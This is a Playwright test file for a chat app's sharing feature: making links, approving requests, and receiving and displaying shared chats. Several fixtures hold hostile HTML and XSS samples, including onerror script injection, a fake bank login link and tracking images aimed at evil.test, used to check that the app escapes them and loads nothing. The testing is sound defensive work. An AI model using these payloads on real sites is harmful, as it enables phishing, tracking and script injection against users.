import { expect, test, type Locator, type Page } from "@playwright/test";
import { decode, encode } from "@msgpack/msgpack";
import { captureRun, openDesktop, PHONES, runEvents, servePages } from "./harness.ts";

// Sharing a chat: making a link, approving who asks, and taking a chat that someone shares.

const DAY = 86_400_000;
const CODE = "K7QF-9M2T-XR4D";
/// Version 1, a server whose ID starts with 0a0b0c0d0e, and a secret.
const TICKET = Buffer.from([1, ...Array.from({ length: 32 }, (_, i) => 10 + i), ...Array(32).fill(7)]).toString("base64url");
const WEB_LINK = `https://thingy.flashmind.com/s#${TICKET}`;
const APP_LINK = `thingy://share#${TICKET}`;

const COPY = { title: "Trip to Lisbon", messages: [{ from: "user", text: "Plan the trip", sent_at: 1 }, { from: "assistant", text: "Here is a plan.", sent_at: 2 }] };
const MADE = { id: "share-1", session_id: "chat-0", title: "Trip to Lisbon", url: null, state: "open", expires_at: Date.now() + 6 * DAY - 60_000 };
const ASKING = { id: "request-1", share_id: "share-1", title: "Trip to Lisbon", code: CODE, claimed_name: "Ana", person: null };
const WAITING = { id: "in-1", code: CODE, state: "waiting", title: null, copy: null, newest_only: false, refusal: null, from: null };
const READY = { ...WAITING, state: "ready", title: "Trip to Lisbon", copy: COPY };

const user = (text: string, at: number, html: string, copied = false) => ({ role: "user", text, html, at, images: [], model: "", thinking: "", copied });
const reply = (html: string, copied = false) => ({ role: "assistant", at: null, steps: [{ kind: "text", html }], replies: [], model: "", cut_short: false, stopped: null, copied });
const chat = (id: string, title: string, shared_from: string | null = null) => ({ id, title, pinned: false, updated_at: Date.now(), archived: false, unread: false, shared_from });

const APP = {
  list_sessions: [chat("chat-0", "Trip to Lisbon")], open_session: [user("Plan the trip", 1, "<p>Plan the trip</p>"), reply("<p>Here is a plan.</p>")],
  session_agents: [], session_files: [], session_sources: [], alerts_list: [],
  list_shares: [], list_share_requests: [], list_incoming_shares: [], list_share_people: [], preview_share: COPY,
  center_palette_index: { chats: [], memories: [], routines: [] }, center_find_text: [],
  prompt_markup: "<p>Plan the trip</p>", document_html: "<p>Here is a plan.</p>",
};

const calls = (page: Page, command: string) => page.evaluate(name => window.__navigation.calls().filter(call => call.command === name).map(call => call.args), command);
const respond = (page: Page, command: string, value: unknown) => page.evaluate(([name, answer]) => window.__navigation.respond(name as string, answer), [command, value] as const);
const sharesChanged = (page: Page) => page.evaluate(() => window.__navigation.emit("shares-changed", null));
const dialog = (page: Page) => page.getByRole("dialog");

async function openChat(page: Page, responses: Record<string, unknown> = {}, id = "chat-0") {
  await openDesktop(page, { ...APP, ...responses });
  await page.evaluate(session => window.__navigation.open({ chat: { session } }), id);
  await expect(page.locator(".turn").first()).toBeVisible();
}
async function openShare(page: Page, responses: Record<string, unknown> = {}): Promise<Locator> {
  await openChat(page, responses);
  await page.locator("#tools").getByRole("button", { name: "Share" }).click();
  return dialog(page);
}
/// The app was opened with `link`.
async function follow(page: Page, link: string): Promise<Locator> {
  await respond(page, "take_share_link", link);
  await page.evaluate(() => window.__navigation.emit("share-link", null));
  return dialog(page);
}
async function openBell(page: Page): Promise<Locator> {
  await page.getByRole("button", { name: /Notifications/ }).click();
  return page.locator(".nt-pop");
}
/// Every address outside the app that the page asked for.
function outside(page: Page): string[] {
  const asked: string[] = [];
  page.on("request", request => { if (new URL(request.url()).hostname !== "app.test" && /^https?:/.test(request.url())) asked.push(request.url()); });
  return asked;
}
const PIXEL = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==", "base64");
const servePictures = (page: Page) => page.route("https://evil.test/**", route => route.fulfill({ body: PIXEL, contentType: "image/png" }));

test.describe("sharing", () => {
  test("Share shows the text, then copies a link", async ({ page }) => {
    const chromium = page.context().browser()?.browserType().name() === "chromium";
    if (chromium) await page.context().grantPermissions(["clipboard-read", "clipboard-write"]);
    const sheet = await openShare(page, { make_share: { ...MADE, url: WEB_LINK } });
    await expect(sheet).toHaveAccessibleName("Share “Trip to Lisbon”");
    await expect(sheet.getByRole("region", { name: "Preview" })).toContainText("Here is a plan.");
    await expect(sheet).toContainText("Only text. No files or tool results.");
    await expect(sheet).toContainText("They keep their copy: you cannot take it back.");
    await expect(sheet).toContainText("7 days");
    expect(await calls(page, "make_share")).toEqual([]);

    await sheet.getByRole("button", { name: "Copy link" }).click();
    await expect(sheet.getByRole("textbox", { name: "Share link" })).toHaveValue(WEB_LINK);
    await expect(sheet).toContainText("shown only once");
    expect(await calls(page, "make_share")).toEqual([{ session: "chat-0", person: null }]);
    if (chromium) expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(WEB_LINK);

    // The link stays out of the page's stored state and out of what the page logs.
    const kept = await page.evaluate(() => JSON.stringify([{ ...localStorage }, { ...sessionStorage }, history.state, window.__navigation.calls().filter(call => call.command === "log_webview")]));
    expect(kept).not.toContain(TICKET);
  });

  test("a saved person can be picked, and forgotten after a question", async ({ page }) => {
    const people = [{ id: "person-1", name: "Ana" }, { id: "person-2", name: "Bob" }];
    const sheet = await openShare(page, { list_share_people: people, make_share: { ...MADE, state: "bound", url: WEB_LINK } });
    await sheet.getByRole("radio", { name: /^Ana/ }).check();
    await sheet.getByRole("button", { name: "Forget Ana" }).click();
    const question = page.getByRole("dialog", { name: "Forget Ana?" });
    await respond(page, "list_share_people", people.slice(1));
    await question.getByRole("button", { name: "Forget", exact: true }).click();
    await expect(sheet.getByRole("radio", { name: /^Ana/ })).toHaveCount(0);
    expect(await calls(page, "remove_share_person")).toEqual([{ id: "person-1" }]);

    // Nobody is picked in their place without a click.
    await expect(sheet.getByRole("radio", { name: /^Anyone/ })).toBeChecked();
    await sheet.getByRole("radio", { name: /^Bob/ }).check();
    await sheet.getByRole("button", { name: "Copy link" }).click();
    await expect.poll(() => calls(page, "make_share")).toEqual([{ session: "chat-0", person: "person-2" }]);
  });

  test("a chat that changed since the preview is shown again before a link is made", async ({ page }) => {
    const sheet = await openShare(page, { make_share: { ...MADE, url: WEB_LINK } });
    await expect(sheet.getByRole("region", { name: "Preview" })).toBeVisible();
    await respond(page, "preview_share", { ...COPY, messages: [...COPY.messages, { from: "user", text: "One more thing", sent_at: 3 }] });
    await sheet.getByRole("button", { name: "Copy link" }).click();
    await expect(sheet).toContainText("The chat changed.");
    expect(await calls(page, "make_share")).toEqual([]);
    await sheet.getByRole("button", { name: "Copy link" }).click();
    await expect.poll(async () => (await calls(page, "make_share")).length).toBe(1);
  });

  test("an open link shows in its chat and can be cancelled, or says that it arrived", async ({ page }) => {
    await openChat(page, { list_shares: [MADE], cancel_share: null });
    const note = page.getByRole("note", { name: "Open link" });
    await expect(note).toContainText("expires in 6 days");
    await respond(page, "list_shares", [{ ...MADE, state: "delivered" }]);
    await note.getByRole("button", { name: "Cancel link" }).click();
    await expect(page.locator("#bar")).toContainText("It arrived before you cancelled it.");
    expect(await calls(page, "cancel_share")).toEqual([{ id: "share-1" }]);

    await respond(page, "list_shares", [MADE]);
    await sharesChanged(page);
    await page.locator("#tools").getByRole("button", { name: "Share" }).click();
    await respond(page, "list_shares", [{ ...MADE, state: "cancelled" }]);
    await dialog(page).getByRole("button", { name: "Cancel link" }).click();
    await expect(dialog(page)).toContainText("The link is cancelled.");
    await expect(dialog(page).getByRole("button", { name: "Cancel link" })).toHaveCount(0);
  });

  test("an older server's refusal is shown", async ({ page }) => {
    await openChat(page);
    await page.evaluate(() => window.__navigation.rejectWith("preview_share", "Update your Thingy server to share chats."));
    await page.locator("#tools").getByRole("button", { name: "Share" }).click();
    await expect(dialog(page)).toContainText("Update your Thingy server to share chats.");
    await expect(dialog(page).getByRole("button", { name: "Copy link" })).toHaveCount(0);
  });

  test("the chat list shares a chat too", async ({ page }) => {
    await openChat(page);
    await page.locator("#side .cc-chat").first().click({ button: "right" });
    await page.getByRole("menuitem", { name: "Share…" }).click();
    await expect(dialog(page)).toHaveAccessibleName("Share “Trip to Lisbon”");
    await page.keyboard.press("Escape");
    await page.evaluate(() => window.__navigation.open("chats"));
    await expect(page.locator(".dchat").first()).toBeVisible();
    await page.keyboard.press("Tab");
    await page.locator(".dchat").getByRole("button", { name: "Share" }).click();
    await expect(dialog(page)).toHaveAccessibleName("Share “Trip to Lisbon”");
  });
});

test.describe("approving", () => {
  test("a request shows its code, marks the claimed name, and Approve sends the typed name", async ({ page }) => {
    await openChat(page, { list_share_requests: [ASKING] });
    await expect(page.locator(".nt-n")).toHaveText("1");
    const card = (await openBell(page)).getByRole("group", { name: /Trip to Lisbon/ });
    await expect(card).toContainText("Someone wants “Trip to Lisbon”");
    await expect(card.getByLabel("Code")).toHaveText(CODE);
    await expect(card).toContainText("Check it with them first.");
    await expect(card).toContainText("Calls itself “Ana”. Nobody checked this name.");

    const name = card.getByRole("textbox", { name: "Save this person as" });
    await expect(name).toHaveValue("");
    await name.fill("Ana from work");
    // Another change does not take the typed name away, and Enter approves nothing.
    await sharesChanged(page);
    await name.press("Enter");
    await page.keyboard.press("Escape");
    await page.keyboard.press(`${test.info().project.name === "Windows" ? "Control" : "Meta"}+b`);
    await page.keyboard.press("Enter");
    expect(await calls(page, "answer_share_request")).toEqual([]);

    await name.fill("  Ana from work ");
    await respond(page, "list_share_requests", []);
    await card.getByRole("button", { name: "Approve" }).click();
    await expect.poll(() => calls(page, "answer_share_request")).toEqual([{ id: "request-1", approve: true, saveAs: "Ana from work" }]);
    await expect(card).toHaveCount(0);
    await expect(page.locator(".nt-n")).toHaveCount(0);
  });

  test("Refuse saves nobody, a saved person is named, and Clear leaves requests alone", async ({ page }) => {
    const saved = { ...ASKING, id: "request-2", claimed_name: "Bob", person: "Ana" };
    await openChat(page, { list_share_requests: [saved], alerts_list: [{ session_id: "alert", at: 5, title: "Alert", text: "Details", source: "assistant", read: false }] });
    const bell = await openBell(page), card = bell.getByRole("group", { name: /Trip to Lisbon/ });
    await expect(card).toContainText("Ana wants “Trip to Lisbon”");
    await expect(card).not.toContainText("Bob");
    await expect(card.getByRole("textbox")).toHaveCount(0);
    await bell.getByRole("button", { name: "Clear" }).click();
    await expect(card).toBeVisible();

    await page.evaluate(() => window.__navigation.rejectOnce("answer_share_request"));
    await card.getByRole("button", { name: "Refuse" }).click();
    await expect(card.getByRole("alert")).toContainText("Requested test failure");
    await card.getByRole("button", { name: "Refuse" }).click();
    await expect.poll(async () => (await calls(page, "answer_share_request")).at(-1)).toEqual({ id: "request-2", approve: false, saveAs: null });
  });

  test("a hostile title and name are text", async ({ page }) => {
    const asked = outside(page), hostile = `<img src="https://evil.test/a.png" onerror="window.hacked=1"><b>Trip</b>`;
    await openChat(page, { list_share_requests: [{ ...ASKING, title: hostile, claimed_name: hostile }], list_incoming_shares: [{ ...READY, title: hostile, copy: null }], list_sessions: [chat("chat-0", hostile, hostile)], open_session: [user("Plan", 1, "<p>Plan</p>", true)] });
    const bell = await openBell(page);
    await expect(bell.getByRole("group").first()).toContainText(`wants “${hostile}”`);
    await expect(page.getByRole("note", { name: "Shared chat" })).toContainText(`Shared by ${hostile}`);
    await expect(page.locator('img[src*="evil"]')).toHaveCount(0);
    expect(await page.evaluate(() => Reflect.get(window, "hacked"))).toBeUndefined();
    expect(asked).toEqual([]);
  });
});

test.describe("receiving", () => {
  test("a link asks first, then shows its code while it waits, then the chat to add", async ({ page }) => {
    await openChat(page, { open_share: WAITING, list_incoming_shares: [WAITING] });
    const sheet = await follow(page, APP_LINK);
    await expect(sheet).toContainText("0a0b0c0d0e");
    await expect(sheet).toContainText("Ask for this chat?");
    await expect(sheet).toContainText("your IP address");
    await expect(sheet.getByRole("button", { name: "Cancel" })).toBeVisible();
    expect(await calls(page, "open_share")).toEqual([]);

    await sheet.getByRole("button", { name: "Ask", exact: true }).click();
    await expect(sheet.getByLabel("Code")).toHaveText(CODE);
    await expect(sheet).toContainText("You can close this.");
    expect(await calls(page, "open_share")).toEqual([{ link: APP_LINK }]);

    await respond(page, "list_incoming_shares", [{ ...READY, newest_only: true }]);
    await sharesChanged(page);
    await expect(sheet.getByRole("region", { name: "Preview" })).toContainText("Here is a plan.");
    await expect(sheet).toContainText("Trip to Lisbon");
    await expect(sheet).toContainText("starts with only the newest part");
    expect((await calls(page, "list_incoming_shares")).at(-1)).toEqual({ copyOf: "in-1" });

    await respond(page, "answer_incoming_share", chat("chat-9", "Trip to Lisbon", "Ana"));
    await respond(page, "list_sessions", [chat("chat-9", "Trip to Lisbon", "Ana"), ...APP.list_sessions]);
    await respond(page, "open_session", [user("Plan the trip", 1, "<p>Plan the trip</p>", true), reply("<p>Here is a plan.</p>", true)]);
    await sheet.getByRole("button", { name: "Add" }).click();
    await expect(sheet).toHaveCount(0);
    expect(await calls(page, "answer_incoming_share")).toEqual([{ id: "in-1", add: true }]);
    await expect.poll(async () => (await calls(page, "open_session")).at(-1)).toEqual({ id: "chat-9" });
    const note = page.getByRole("note", { name: "Shared chat" });
    await expect(note).toContainText("Shared by Ana");
    await expect(note).toContainText("starts with only the newest part");
  });

  test("a closed wait goes on in the bell, a refusal says why, and Discard asks nothing more", async ({ page }) => {
    await openChat(page, { list_incoming_shares: [{ ...READY, copy: null }] });
    await expect(page.locator(".nt-n")).toHaveText("1");
    await respond(page, "list_incoming_shares", [READY]);
    await (await openBell(page)).getByRole("button", { name: /Trip to Lisbon/ }).click();
    await dialog(page).getByRole("button", { name: "Discard" }).click();
    await expect(dialog(page)).toHaveCount(0);
    expect(await calls(page, "answer_incoming_share")).toEqual([{ id: "in-1", add: false }]);

    await respond(page, "list_incoming_shares", [{ ...WAITING, state: "unavailable", refusal: "too_complex" }]);
    await sharesChanged(page);
    await (await openBell(page)).getByRole("button", { name: /did not arrive/ }).click();
    await expect(dialog(page)).toContainText("too complex to check");
  });

  test("a link can be pasted, and other text is refused before anything is asked", async ({ page }) => {
    await openChat(page, { open_share: { ...WAITING, state: "added" } });
    await page.locator("#side").getByRole("button", { name: "Open a share link" }).click();
    const sheet = dialog(page), field = sheet.getByRole("textbox", { name: "Share link" });
    await field.fill("https://example.com/s#abc");
    await sheet.getByRole("button", { name: "Next" }).click();
    await expect(sheet.getByRole("alert")).toHaveText("This is not a share link.");
    await field.fill(`Here it is: ${WEB_LINK} see you`);
    await field.press("Enter");
    await expect(sheet).toContainText("Ask for this chat?");
    expect(await calls(page, "open_share")).toEqual([]);
    await sheet.getByRole("button", { name: "Ask", exact: true }).click();
    await expect(sheet).toContainText("You added this chat already.");
    await page.keyboard.press("Escape");
    await expect(sheet).toHaveCount(0);

    await page.keyboard.press(`${test.info().project.name === "Windows" ? "Control" : "Meta"}+k`);
    await page.getByRole("combobox", { name: "Search" }).fill("share link");
    await page.getByRole("option", { name: "Open a share link" }).click();
    await expect(field).toBeFocused();
  });
});

const HOSTILE = `<h2>Notes</h2><p>See <a href="https://evil.test/login">your bank</a> <img src="https://evil.test/track.png?who=me" alt="Beach"></p>
<div class="am-scrim" style="background:url(https://evil.test/css.png)">covered</div>
<pre><code class="language-svg">&lt;svg&gt;&lt;/svg&gt;</code></pre><pre><code class="language-openui">root = Card()</code></pre><pre><code class="language-mermaid">graph TD</code></pre>
<div class="dprods"><a class="dprod-card" href="https://evil.test/shop"><span class="dprod-img"><img src="https://evil.test/shop.png"></span></a></div>
<video src="https://evil.test/v.mp4" poster="https://evil.test/poster.png" autoplay></video><picture><source srcset="https://evil.test/set.png"><img src="https://evil.test/set2.png"></picture>
<form action="https://evil.test/form"><input type="image" src="https://evil.test/button.png"><button>Allow</button></form><style>@import "https://evil.test/style.css";</style>`;
const COPIED = [user("Plan the trip", 1, HOSTILE, true), { ...reply(HOSTILE, true), stopped: "stopped" }];
const SHARED = { list_sessions: [chat("chat-0", "Trip to Lisbon", CODE)], open_session: [...COPIED, user("My own question", 3, "<p>My own question</p>"), reply(`<p>As they said: <img src="https://evil.test/again.png" alt="Again"></p>`)] };

test.describe("an added chat", () => {
  test("loads nothing by itself, draws no live card and shows where links go", async ({ page }) => {
    await servePictures(page);
    const asked = outside(page);
    await openChat(page, SHARED);
    const copied = page.locator(".turn.copied");
    await expect(copied).toHaveCount(1);
    await expect(copied.locator("iframe, form, video, input, style, .oui-host, .am-scrim, .dprods, .dreplytext [style], .said [style]")).toHaveCount(0);
    await expect(copied.locator("img")).toHaveCount(0);
    await expect(copied).toContainText("evil.test/login");
    await expect(copied).toContainText("root = Card()");
    await page.waitForLoadState("networkidle");
    expect(asked).toEqual([]);

    // A click loads that one picture, in the prompt as in the reply.
    await copied.locator(".dcoderen.user").getByRole("button", { name: "Load picture: Beach, evil.test/track.png?who=me" }).click();
    await expect(copied.locator(".dcoderen.user img")).toHaveCount(1);
    await expect.poll(() => asked).toEqual(["https://evil.test/track.png?who=me"]);
    await page.getByRole("button", { name: "Load picture: Again, evil.test/again.png" }).click();
    await expect.poll(() => asked.length).toBe(2);
    await expect(page.locator("#viewer")).toHaveCount(0);
  });

  test("a tag's name in a picture's description adds nothing to the page", async ({ page }) => {
    const alt = `<pre onpointerenter="window.hacked=1" autofocus onfocus="window.hacked=1">`, html = `<p><img src="https://evil.test/a.png" alt='${alt}'></p>`;
    await openChat(page, { ...SHARED, open_session: [user("Plan", 1, html, true), reply(html, true), user("Mine", 3, "<p>Mine</p>"), reply(html)] });
    const held = page.locator(".dheldpic");
    await expect(held).toHaveCount(3);
    for (const place of await held.all()) {
      await place.hover();
      await expect(place.locator("b")).toHaveText(alt);
      expect(await place.evaluate(el => el.getAttributeNames().filter(name => name.startsWith("on") || name === "autofocus"))).toEqual([]);
    }
    expect(await page.evaluate(() => Reflect.get(window, "hacked"))).toBeUndefined();
  });

  test("says who shared it, where the copy ends, and offers no Edit or Retry on copied messages", async ({ page }) => {
    await openChat(page, SHARED);
    await expect(page.getByRole("note", { name: "Shared chat" })).toContainText(`Shared by ${CODE}`);
    const turns = page.locator(".turn");
    await expect(turns.first().getByRole("button", { name: "Edit message" })).toHaveCount(0);
    await expect(turns.first().getByRole("button", { name: "Retry" })).toHaveCount(0);
    await expect(turns.nth(1).getByRole("button", { name: "Edit message" })).toHaveCount(1);
    const end = page.getByRole("separator", { name: /shared chat ends here/ });
    await expect(end).toBeVisible();
    const order = await page.evaluate(() => [...document.querySelectorAll("#body .turn, #body .dshared-end")].map(el => el.className.includes("dshared-end") ? "end" : el.className.includes("copied") ? "copied" : "own"));
    expect(order).toEqual(["copied", "end", "own"]);
  });

  test("a streamed reply that repeats a picture waits for a click", async ({ page }) => {
    const asked = outside(page);
    await openChat(page, SHARED);
    await captureRun(page);
    await page.locator("#ask").fill("Summarize it");
    await page.locator("#ask").press("Enter");
    const send = await runEvents(page);
    await send({ kind: "started", run_id: "run", session_id: "chat-0" });
    for (const text of ["<p>It says</p>", `<p>It says</p><p>and shows <img src="https://evil.test/live.png" alt="Live"></p>`]) await send({ kind: "text", segment: 0, html: text });
    await expect(page.getByRole("button", { name: "Load picture: Live, evil.test/live.png" })).toBeVisible();
    expect(asked).toEqual([]);
  });

  test("a server that refuses Retry says why, and the chat comes back", async ({ page }) => {
    // A turn the app does not know to be copied, as from a server that did not say.
    const turns = [user("Plan the trip", 1, "<p>Plan the trip</p>"), { ...reply("<p>Half</p>"), stopped: "stopped" }, user("Second", 3, "<p>Second</p>"), reply("<p>Kept reply</p>")];
    await openChat(page, { ...SHARED, open_session: turns });
    await page.evaluate(() => window.__navigation.rejectWith("rerun_prompt", "this message came with a shared chat: it cannot be sent again or edited"));
    await page.getByRole("button", { name: "Retry" }).click();
    await expect(page.locator("#body")).toContainText("this message came with a shared chat");
    await expect(page.locator("#body")).toContainText("Kept reply");
    await expect(page.locator(".turn")).toHaveCount(2);
  });

  test("the preview loads nothing by itself either", async ({ page }) => {
    await servePictures(page);
    const asked = outside(page);
    await openChat(page, { list_incoming_shares: [READY], prompt_markup: HOSTILE, document_html: HOSTILE });
    await (await openBell(page)).getByRole("button", { name: /Trip to Lisbon/ }).click();
    const preview = dialog(page).getByRole("region", { name: "Preview" });
    await expect(preview).toContainText("evil.test/login");
    await expect(preview.locator("img, iframe, form, video, style, [style]")).toHaveCount(0);
    await page.waitForLoadState("networkidle");
    expect(asked).toEqual([]);
    await preview.getByRole("button", { name: /^Load picture: Beach/ }).first().click();
    await expect.poll(() => asked).toEqual(["https://evil.test/track.png?who=me"]);
    // A link opens in the browser, never in the app's page.
    await preview.getByRole("link", { name: "your bank" }).first().click();
    await expect.poll(() => calls(page, "open_url")).toEqual([{ url: "https://evil.test/login" }]);
    expect(page.url()).toBe("https://app.test/center.html");
  });

  test("a save from a shared chat offers no Always", async ({ page }) => {
    const approval = { role: "approval", query_id: "q", app: "Memory", action: "save a memory from a shared chat", fields: [], arguments: "" };
    await openChat(page, { ...SHARED, open_session: [...SHARED.open_session, approval] });
    await expect(page.locator(".dcard").getByRole("button", { name: /Allow/ }).first()).toBeVisible();
    await expect(page.locator(".dcard").getByRole("button", { name: /always/i })).toHaveCount(0);
  });
});

for (const [phone, use] of Object.entries(PHONES)) test.describe(`on ${phone}`, () => {
  test.use(use);

  const fits = async (page: Page, box: Locator) => {
    const at = (await box.boundingBox())!, { width } = page.viewportSize()!;
    expect(at.x).toBeGreaterThanOrEqual(0);
    expect(at.x + at.width).toBeLessThanOrEqual(width);
    expect(await box.evaluate(el => el.scrollWidth <= el.clientWidth)).toBe(true);
    for (const button of await box.getByRole("button").all()) if (await button.isVisible()) expect((await button.boundingBox())!.height).toBeGreaterThanOrEqual(32);
  };

  test("share, approve and receive work with a finger", async ({ page }) => {
    await openChat(page, { list_share_requests: [ASKING], list_shares: [MADE], open_share: WAITING, list_incoming_shares: [WAITING], make_share: { ...MADE, url: WEB_LINK } });
    await expect(page.getByRole("note", { name: "Open link" })).toBeInViewport();
    await page.getByRole("button", { name: /Notifications/ }).tap();
    const card = page.locator(".nt-pop").getByRole("group", { name: /Trip to Lisbon/ });
    await fits(page, card);
    await card.getByRole("button", { name: "Approve" }).tap();
    await expect.poll(() => calls(page, "answer_share_request")).toEqual([{ id: "request-1", approve: true, saveAs: null }]);
    await page.goBack();

    await page.getByRole("button", { name: "Back", exact: true }).tap();
    await page.locator("#side").getByRole("button", { name: "Open a share link" }).tap();
    const sheet = dialog(page);
    await sheet.getByRole("textbox", { name: "Share link" }).fill(APP_LINK);
    await sheet.getByRole("button", { name: "Next" }).tap();
    await fits(page, sheet);
    await sheet.getByRole("button", { name: "Ask", exact: true }).tap();
    await expect(sheet.getByLabel("Code")).toHaveText(CODE);
    await fits(page, sheet);
    await page.goBack();
    await expect(sheet).toHaveCount(0);

    await page.getByRole("button", { name: "Menu", exact: true }).tap();
    await page.locator("#side .cc-chat .open").first().click({ button: "right" });
    await page.getByRole("menuitem", { name: "Share…" }).tap();
    await expect(sheet.getByRole("button", { name: "Copy link" })).toBeVisible();
    await fits(page, sheet);
    await sheet.getByRole("button", { name: "Copy link" }).tap();
    await expect(sheet.getByRole("textbox", { name: "Share link" })).toHaveValue(WEB_LINK);
    await fits(page, sheet);
  });
});

test("the web app takes a pasted link and marks another person's messages", async ({ page }) => {
  const id = "01234567-89ab-cdef-0123-456789abcdef", bytes = Uint8Array.from(Buffer.from(id.replaceAll("-", ""), "hex"));
  const mine = { id, title: "Trip to Lisbon", pinned: false, updated_at: Date.now(), archived: false, unread: false, shared_from: "Ana" };
  const share = { ...READY, id: bytes }, waiting = { ...WAITING, id: bytes };
  const theirs = [[0, "Plan ![Beach](https://evil.test/track.png)", 1, null], [1, "```svg\n<svg></svg>\n```", 2, [], null, "", ""]], own = [[0, "My own question", 3, null], [1, "Mine", 4, [], null, "", ""]];
  const asked: { op: string; body: Record<string, unknown> }[] = [], outer = outside(page);
  const answers: Record<string, unknown> = {
    ListSessions: [mine], GetSession: [...theirs, ...own], ListActiveRuns: [], ListIncomingShares: [waiting], OpenShare: waiting, AnswerIncomingShare: mine,
    SyncSession: { more: false, turns: [{ revision: { id: 1 }, copied: true, entries: theirs }, { revision: { id: 2 }, copied: false, entries: own }] },
  };

  await servePages(page);
  await page.route("https://app.test/v1/server", route => route.fulfill({ body: Buffer.from(encode({ id: "ab".repeat(32), login: false })), contentType: "application/msgpack" }));
  await page.route("https://app.test/v1/session", route => route.fulfill({ body: Buffer.from(encode({ token: "t", expires_in: 3600 })), contentType: "application/msgpack" }));
  let send: (message: unknown) => void = () => {};
  await page.routeWebSocket("wss://app.test/v1/ws", socket => {
    send = message => socket.send(Buffer.from(encode(message)));
    socket.onMessage(raw => {
      if (typeof raw === "string") return;
      const frame = decode(new Uint8Array(raw)) as { type: string; id: number; op: string; body: Uint8Array };
      if (frame.type === "auth") return send({ type: "authed", server: "s", key: "k", guest: false });
      if (frame.type !== "request") return;
      asked.push({ op: frame.op, body: decode(frame.body) as Record<string, unknown> });
      send(frame.op in answers ? { type: "reply", id: frame.id, body: encode(answers[frame.op]) } : { type: "error", id: frame.id, status: 400, refused: null, error: [0, `${frame.op} is not a request`] });
    });
  });
  await page.goto("https://app.test/web.html");

  await page.locator("#side").getByRole("button", { name: "Open a share link" }).click();
  const sheet = dialog(page);
  await sheet.getByRole("textbox", { name: "Share link" }).fill(WEB_LINK);
  await sheet.getByRole("button", { name: "Next" }).click();
  await sheet.getByRole("button", { name: "Ask", exact: true }).click();
  await expect(sheet.getByLabel("Code")).toHaveText(CODE);
  expect(asked.find(call => call.op === "OpenShare")?.body).toEqual({ link: APP_LINK });

  // A notice in no chat says that something changed: the copy is here.
  answers.ListIncomingShares = [share];
  send({ type: "event", body: encode([0, 7, { title: "A chat shared with you is here", body: "", session_id: "" }]) });
  await sheet.getByRole("button", { name: "Add" }).click();
  expect(asked.find(call => call.op === "AnswerIncomingShare")?.body).toEqual({ id: bytes, add: true });

  await expect(page.getByRole("note", { name: "Shared chat" })).toContainText("Shared by Ana");
  await expect(page.locator(".turn")).toHaveCount(2);
  await expect(page.locator(".turn.copied")).toHaveCount(1);
  await expect(page.locator(".turn.copied").getByRole("button", { name: /^Load picture: Beach/ })).toBeVisible();
  await expect(page.locator(".turn.copied iframe")).toHaveCount(0);
  expect(outer).toEqual([]);

  // An older server does not know these requests.
  await page.locator("#tools").getByRole("button", { name: "Share" }).click();
  await expect(sheet).toContainText("Update your Thingy server to share chats.");
});
